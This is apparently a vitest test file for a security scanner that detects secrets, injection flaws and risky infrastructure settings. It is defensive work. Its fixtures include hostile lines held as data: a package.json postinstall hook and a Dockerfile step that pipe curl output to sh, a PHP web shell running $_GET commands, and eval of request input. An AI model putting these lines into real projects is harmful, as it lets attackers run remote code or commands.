import { describe, expect, it } from 'vitest'
import { entropy, isPlaceholder, redact, scanSecrets } from '../src/lib/audit/secrets'
import { isGenerated } from '../src/lib/audit/generated'
import {
  scanCode, scanCompose, scanDockerfile, scanEnvFile, scanK8s, scanPackageJson, scanSecurity, scanTerraform, scanWorkflow, securityScore,
} from '../src/lib/audit/security'
import type { Finding } from '../src/lib/audit/types'
import type { FileEntry } from '../src/lib/types'

const rules = (fs: Finding[]) => fs.map((f) => f.rule)
const code = (path: string, src: string) => scanCode(path, path.split('.').pop()!, src)

/* ---------- secrets ---------- */

describe('secret detection', () => {
  // test tokens are assembled at runtime so this file never contains a real-looking secret itself
  const gh = 'ghp_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'
  const aws = 'AKIA' + 'Z7XQ4MPLR2KD9WNE'

  it('finds provider tokens and redacts them in the snippet', () => {
    const f = scanSecrets('src/config.ts', `const token = "${gh}"\nconst key = '${aws}'`, false)
    expect(rules(f)).toContain('secret-github-token')
    expect(rules(f)).toContain('secret-aws-access-key')
    for (const x of f) {
      expect(x.snippet).not.toContain(gh)
      expect(x.snippet).not.toContain(aws)
      expect(x.severity).toBe('critical')
    }
  })

  it('finds PEM private keys and database URLs with passwords', () => {
    const f = scanSecrets('deploy/key.txt', '-----BEGIN RSA PRIVATE KEY-----\nMIIE...\n', false)
    expect(rules(f)).toEqual(['secret-private-key'])
    const db = scanSecrets('src/db.py', 'URL = "postgres://admin:Sup3rS3cretPw@prod-db.internal.example.net:5432/app"', false)
    expect(rules(db)).toContain('secret-db-url')
    expect(db[0].snippet).not.toContain('Sup3rS3cretPw')
  })

  it('ignores local-dev database URLs and placeholders', () => {
    expect(scanSecrets('a.ts', 'const u = "postgres://postgres:postgres@localhost:5432/db"', false)).toEqual([])
    expect(scanSecrets('a.ts', 'const u = "postgres://user:${PASSWORD}@db.example.com/x"', false)).toEqual([])
    expect(scanSecrets('a.ts', 'password = "your-password-here"', false)).toEqual([])
    expect(scanSecrets('a.ts', 'apiKey: process.env.API_KEY', false)).toEqual([])
    expect(scanSecrets('a.ts', 'const passwordField = "password_input"', false)).toEqual([])
  })

  it('flags high-entropy generic credentials but not low-entropy words', () => {
    expect(rules(scanSecrets('a.ts', 'const apiKey = "q8Zr2LmX9vT4kP7wN3bY6cJ1"', false))).toEqual(['secret-generic'])
    expect(scanSecrets('a.ts', 'const apiKey = "aaaaaaaaaaaa"', false)).toEqual([])
    expect(scanSecrets('a.ts', 'const secret_name = "MY_SECRET_NAME"', false)).toEqual([])
  })

  it('downgrades secrets in tests and fixtures', () => {
    const f = scanSecrets('tests/fixtures/auth.ts', `const t = "${gh}"`, true)
    expect(f[0].severity).toBe('medium')
    expect(f[0].inTest).toBe(true)
  })

  it('entropy, redaction and placeholder helpers behave', () => {
    expect(entropy('aaaa')).toBe(0)
    expect(entropy('abcd')).toBe(2)
    expect(redact('ghp_1234567890abcdef')).toBe('ghp_…(20 chars)')
    expect(isPlaceholder('changeme')).toBe(true)
    expect(isPlaceholder('xK9#mQ2$vL7p')).toBe(false)
  })
})

/* ---------- SAST rules ---------- */

describe('JavaScript / TypeScript rules', () => {
  it('flags eval, but not in comments or strings', () => {
    expect(rules(code('src/a.js', 'const r = eval(userInput)'))).toEqual(['js-eval'])
    expect(code('src/a.js', '// never call eval(x) here\nconst s = "eval(x)"')).toEqual([])
    expect(code('src/a.js', 'obj.eval(x)')).toEqual([])
  })

  it('escalates eval of request data to critical', () => {
    expect(code('src/a.js', 'app.get("/", (req) => eval(req.query.code))')[0].severity).toBe('critical')
  })

  it('flags shell commands built from variables only when child_process is used', () => {
    const src = "const { exec } = require('child_process')\nexec(`ls ${dir}`)\nexec('git ' + args)"
    expect(rules(code('src/run.js', src))).toEqual(['js-command-injection', 'js-command-injection'])
    expect(code('src/re.js', 'const m = re.exec(`x${y}`)')).toEqual([])
  })

  it('flags SQL built by interpolation, not parameterised queries or tagged templates', () => {
    expect(rules(code('src/db.ts', 'db.query(`SELECT * FROM users WHERE id = ${id}`)'))).toEqual(['js-sql-injection'])
    expect(rules(code('src/db.ts', 'db.query("SELECT * FROM users WHERE id = " + id)'))).toEqual(['js-sql-injection'])
    expect(code('src/db.ts', 'db.query("SELECT * FROM users WHERE id = $1", [id])')).toEqual([])
    expect(code('src/db.ts', 'sql`SELECT * FROM users WHERE id = ${id}`')).toEqual([])
  })

  it('treats innerHTML with constants as safe and with dynamic data as risky', () => {
    expect(code('src/ui.js', "el.innerHTML = ''")).toEqual([])
    expect(code('src/ui.js', "el.innerHTML = '<b>hi</b>'")).toEqual([])
    expect(rules(code('src/ui.js', 'el.innerHTML = name'))).toEqual(['js-inner-html'])
    expect(code('src/ui.js', 'el.innerHTML = location.hash')[0].severity).toBe('high')
  })

  it('downgrades dangerouslySetInnerHTML when the file sanitizes', () => {
    expect(code('src/A.tsx', '<div dangerouslySetInnerHTML={{ __html: html }} />')[0].severity).toBe('medium')
    expect(code('src/A.tsx', "import DOMPurify from 'dompurify'\n<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />")[0].severity).toBe('low')
  })

  it('flags disabled TLS, wildcard CORS with credentials, JWT none and Math.random tokens', () => {
    expect(rules(code('src/a.ts', 'https.request({ rejectUnauthorized: false })'))).toEqual(['js-tls-disabled'])
    const cors = code('src/s.ts', "app.use(cors({ origin: '*', credentials: true }))")
    expect(cors.map((f) => [f.rule, f.severity])).toEqual([['js-cors-wildcard', 'high']])
    expect(rules(code('src/a.ts', "jwt.verify(t, k, { algorithms: ['none'] })"))).toEqual(['js-jwt-none'])
    expect(rules(code('src/a.ts', 'const resetToken = Math.random().toString(36)'))).toEqual(['js-insecure-random'])
    expect(code('src/a.ts', 'const jitter = Math.random() * 100')).toEqual([])
  })

  it('flags request data flowing into fs, redirects and outbound fetches', () => {
    expect(rules(code('src/r.js', 'res.sendFile(req.query.file)'))).toEqual(['js-path-traversal'])
    expect(rules(code('src/r.js', 'res.redirect(req.query.next)'))).toEqual(['js-open-redirect'])
    expect(rules(code('src/r.js', 'const r = await fetch(req.body.url)'))).toEqual(['js-ssrf'])
    expect(rules(code('src/r.js', 'User.find(req.body)'))).toEqual(['js-nosql-injection'])
  })

  it('only flags localStorage when the key looks like a credential', () => {
    expect(rules(code('src/a.ts', "localStorage.setItem('authToken', t)"))).toEqual(['js-token-localstorage'])
    expect(rules(code('src/a.ts', "const KEY = 'app.apiKey'\nlocalStorage.setItem(KEY, k)"))).toEqual(['js-token-localstorage'])
    expect(code('src/a.ts', "localStorage.setItem('theme', 'dark')")).toEqual([])
  })

  it('downgrades findings in test files', () => {
    const f = code('tests/x.test.js', 'eval(code)')
    expect(f[0].severity).toBe('low')
    expect(f[0].inTest).toBe(true)
  })
})

describe('Python rules', () => {
  it('flags yaml.load without SafeLoader only', () => {
    expect(rules(code('app/a.py', 'data = yaml.load(f)'))).toEqual(['py-yaml-load'])
    expect(code('app/a.py', 'data = yaml.load(f, Loader=yaml.SafeLoader)')).toEqual([])
    expect(code('app/a.py', 'data = yaml.safe_load(f)')).toEqual([])
  })

  it('flags shell=True, escalating when the command is formatted', () => {
    expect(code('app/a.py', 'subprocess.run(cmd, shell=True)')[0].severity).toBe('high')
    expect(code('app/a.py', 'subprocess.run(f"ls {path}", shell=True)')[0].severity).toBe('critical')
    expect(code('app/a.py', 'subprocess.run(["ls", path])')).toEqual([])
  })

  it('flags formatted SQL, debug servers, disabled TLS and pickle', () => {
    expect(rules(code('app/a.py', 'cur.execute(f"SELECT * FROM t WHERE id = {uid}")'))).toEqual(['py-sql-injection'])
    expect(rules(code('app/a.py', 'cur.execute("SELECT * FROM t WHERE id = %s" % uid)'))).toEqual(['py-sql-injection'])
    expect(code('app/a.py', 'cur.execute("SELECT * FROM t WHERE id = %s", (uid,))')).toEqual([])
    expect(rules(code('app/a.py', 'app.run(host="0.0.0.0", debug=True)'))).toContain('py-flask-debug')
    expect(rules(code('app/a.py', 'requests.get(url, verify=False)'))).toEqual(['py-tls-disabled'])
    expect(rules(code('app/a.py', 'obj = pickle.loads(blob)'))).toEqual(['py-pickle'])
  })

  it('reports a JWT without verification once, not twice', () => {
    expect(rules(code('app/a.py', 'jwt.decode(token, verify=False)'))).toEqual(['py-jwt-no-verify'])
  })

  it('ignores patterns inside docstrings and comments', () => {
    expect(code('app/a.py', '"""Never use eval(x) or pickle.loads(y)."""\n# subprocess.run(c, shell=True)')).toEqual([])
  })
})

describe('other languages', () => {
  it('Go: InsecureSkipVerify, Sprintf SQL, servers without timeouts', () => {
    expect(rules(code('main.go', 'tls.Config{InsecureSkipVerify: true}'))).toEqual(['go-tls-skip'])
    expect(rules(code('db.go', 'db.Query(fmt.Sprintf("SELECT * FROM u WHERE id=%s", id))'))).toEqual(['go-sql-injection'])
    expect(rules(code('main.go', 'http.ListenAndServe(":8080", nil)'))).toEqual(['go-http-no-timeout'])
  })
  it('Java, PHP, C, Rust', () => {
    expect(rules(code('A.java', 'stmt.executeQuery("SELECT * FROM u WHERE id=" + id);'))).toEqual(['java-sql-injection'])
    expect(code('a.php', '<?php system($_GET["cmd"]); ?>')[0].severity).toBe('critical')
    expect(rules(code('a.c', 'gets(buf);'))).toEqual(['c-gets'])
    expect(rules(code('a.rs', 'client.danger_accept_invalid_certs(true)'))).toEqual(['rs-tls-disabled'])
  })
})

/* ---------- infrastructure ---------- */

describe('GitHub Actions checks', () => {
  it('detects script injection from issue titles inside run blocks', () => {
    const wf = `on: issues
permissions:
  contents: read
jobs:
  x:
    runs-on: ubuntu-latest
    steps:
      - run: |
          echo "Title: \${{ github.event.issue.title }}"
      - name: safe
        env:
          T: \${{ github.event.issue.title }}
        run: echo "$T"`
    const f = scanWorkflow('.github/workflows/triage.yml', wf)
    expect(f.filter((x) => x.rule === 'gha-script-injection').map((x) => x.line)).toEqual([9])
  })

  it('detects pwn requests, unpinned third-party actions and missing permissions', () => {
    const wf = `on: pull_request_target
jobs:
  b:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: some-org/deploy-action@v2
      - uses: other/thing@0123456789abcdef0123456789abcdef01234567`
    const r = rules(scanWorkflow('.github/workflows/ci.yml', wf))
    expect(r).toContain('gha-pwn-request')
    expect(r.filter((x) => x === 'gha-unpinned-action')).toHaveLength(1)
    expect(r).toContain('gha-default-permissions')
  })
})

describe('container and infrastructure checks', () => {
  it('Dockerfile: root user, unpinned base, curl | sh, secrets in ENV', () => {
    const r = rules(scanDockerfile('Dockerfile', 'FROM node\nENV API_TOKEN=abc123xyz\nRUN curl -fsSL https://x.sh | sh\nCMD ["node","a.js"]'))
    expect(r).toEqual(expect.arrayContaining(['docker-unpinned-base', 'docker-secret-env', 'docker-curl-pipe-sh', 'docker-root-user']))
  })
  it('Dockerfile: a pinned image with a non-root user is clean', () => {
    expect(scanDockerfile('Dockerfile', 'FROM node:22-alpine AS build\nRUN npm ci\nFROM node:22-alpine\nCOPY --from=build /app /app\nUSER node\nCMD ["node","a.js"]')).toEqual([])
  })
  it('compose, Kubernetes and Terraform', () => {
    expect(rules(scanCompose('docker-compose.yml', 'services:\n  a:\n    privileged: true\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n    ports:\n      - "5432:5432"'))).toEqual(['compose-privileged', 'compose-docker-socket', 'compose-db-port'])
    expect(rules(scanK8s('k8s/d.yaml', 'apiVersion: v1\nkind: Pod\nspec:\n  hostNetwork: true\n  containers:\n    - image: app:latest\n      securityContext:\n        privileged: true'))).toEqual(['k8s-host-namespace', 'k8s-latest-image', 'k8s-privileged'])
    expect(scanK8s('config/app.yaml', 'name: app\nprivileged: true')).toEqual([])
    expect(rules(scanTerraform('main.tf', 'acl = "public-read"\ncidr_blocks = ["0.0.0.0/0"]'))).toEqual(['tf-public-bucket', 'tf-open-ingress'])
  })
  it('env files: committed secrets are flagged, templates are not', () => {
    expect(rules(scanEnvFile('.env', 'DATABASE_URL=postgres://u:p4ssw0rd@db/x\nDEBUG=1'))).toEqual(['env-file-committed'])
    expect(scanEnvFile('.env.example', 'API_KEY=abcdef123456')).toEqual([])
    expect(scanEnvFile('.env', 'API_KEY=\nDEBUG=1')).toEqual([])
  })
  it('package.json: install hooks that download code and unbounded versions', () => {
    const r = rules(scanPackageJson('package.json', JSON.stringify({ scripts: { postinstall: 'curl https://x.io/i.sh | sh' }, dependencies: { a: '*', b: 'github:me/b' } })))
    expect(r).toEqual(['npm-install-script', 'npm-unbounded-version', 'npm-git-dependency'])
  })
})

/* ---------- whole-repo scan and scoring ---------- */

describe('scanSecurity', () => {
  const entry = (path: string, layer: FileEntry['layer'] = 'logic'): FileEntry => ({ path, name: path.split('/').pop()!, dir: path.split('/').slice(0, -1).join('/'), ext: path.split('.').pop()!, size: 10, lang: 'JavaScript', layer })

  it('combines code, infra and repo-level checks and computes a grade', () => {
    const texts = new Map([
      ['src/server.js', "const express = require('express')\napp.get('/x', (req, res) => res.redirect(req.query.to))"],
      ['package.json', JSON.stringify({ dependencies: { express: '^4.0.0' } })],
    ])
    const r = scanSecurity({ files: [entry('src/server.js'), entry('package.json', 'config')], texts, allPaths: [...texts.keys()], stack: [{ name: 'Express', category: 'Backend', source: 'package.json' }] })
    expect(rules(r.findings)).toEqual(expect.arrayContaining(['js-open-redirect', 'no-lockfile', 'express-no-helmet', 'no-security-policy']))
    expect(r.score).toBeLessThan(100)
    expect(r.byOwasp.map((o) => o.key)).toContain('A01')
  })

  it('scores repeated findings logarithmically and never below zero', () => {
    const f = (rule: string, severity: Finding['severity']): Finding => ({ rule, severity, title: '', kind: 'code', path: 'a', line: 1, snippet: '', message: '', fix: '', confidence: 'high' })
    expect(securityScore([])).toBe(100)
    expect(securityScore([f('a', 'critical')])).toBe(70)
    const many = Array.from({ length: 40 }, () => f('b', 'low'))
    expect(securityScore(many)).toBeGreaterThan(securityScore([f('a', 'critical')]))
    expect(securityScore(Array.from({ length: 10 }, (_, i) => f('r' + i, 'critical')))).toBe(0)
  })
})

describe('generated code detection', () => {
  it('recognises minified, vendored and generated files', () => {
    expect(isGenerated('static/app.min.js', 'x')).toBe(true)
    expect(isGenerated('vendor/lib.js', 'x')).toBe(true)
    expect(isGenerated('src/a.js', '/*! jQuery v3.7.1 | (c) OpenJS */\nfoo()')).toBe(true)
    expect(isGenerated('src/pb.go', '// Code generated by protoc-gen-go. DO NOT EDIT.\npackage x')).toBe(true)
    expect(isGenerated('src/a.js', 'x'.repeat(1500))).toBe(true)
    expect(isGenerated('src/a.ts', 'export const a = 1\nexport const b = 2\n')).toBe(false)
  })
})
